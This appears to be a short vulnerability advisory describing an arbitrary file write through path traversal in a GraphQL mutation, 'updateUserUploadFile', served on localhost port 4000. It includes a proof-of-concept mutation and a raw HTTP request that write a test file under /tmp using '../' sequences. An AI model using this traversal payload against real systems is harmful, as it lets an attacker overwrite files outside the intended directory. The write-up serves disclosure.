### Introduction

Arbitrary File Write allows attackers to traverse the file system to access files or directories that are outside of the restricted directory and write to files.


### Technical Details

Within the GraphQL endpoint listening at port 4000, a mutation query called `updateUserUploadFile` exists. This query can be accessed by any authenticated user and can be used to traverse the file system and write to files.

```
  mutation {
  updateUserUploadFile(filePath: "../../../../../../tmp/test.txt",fileContent:"foo")
  {
		filePath,
    fileContent
  }
  
  
}
```

Example Request

```
POST /graphql HTTP/1.1
Host: localhost:4000
User-Agent: curl/7.58.0
Accept: */*
content-type: application/json
Content-Length: 184
Connection: close

{"query": "  mutation {\r\n  updateUserUploadFile(filePath: \"../../../../../../tmp/test.txt\",fileContent:\"foo\")\r\n  {\r\n\t\tfilePath,\r\n    fileContent\r\n  }\r\n  \r\n  \r\n}"}

```

### References

